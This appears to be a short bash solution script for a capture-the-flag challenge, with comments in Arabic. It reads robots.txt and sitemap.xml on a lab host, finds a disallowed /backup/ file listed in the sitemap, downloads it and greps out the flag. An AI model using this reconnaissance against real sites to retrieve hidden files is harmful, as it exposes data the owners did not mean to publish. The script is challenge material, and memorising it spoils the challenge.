#!/usr/bin/env bash
# NimbusTech - Dorking
# الميتاداتا العامة (robots.txt + sitemap.xml) تتناقض:
# robots يمنع /backup/ بينما sitemap يعلن مسار ملف داخله بالاسم الكامل.
set -u
TARGET="http://18.185.109.103:8301"

echo "[+] robots.txt - advertises the directories worth looking at"
curl -s "$TARGET/robots.txt"

echo
echo "[+] sitemap.xml - lists a file inside the disallowed /backup/ directory"
curl -s "$TARGET/sitemap.xml" | grep -oE '<loc>[^<]*</loc>'

echo
echo "[+] fetching the leaked backup note"
curl -s "$TARGET/backup/db-notes.txt"

echo
echo "[+] flag"
curl -s "$TARGET/backup/db-notes.txt" | grep -oE 'MOI\{[^}]*\}'
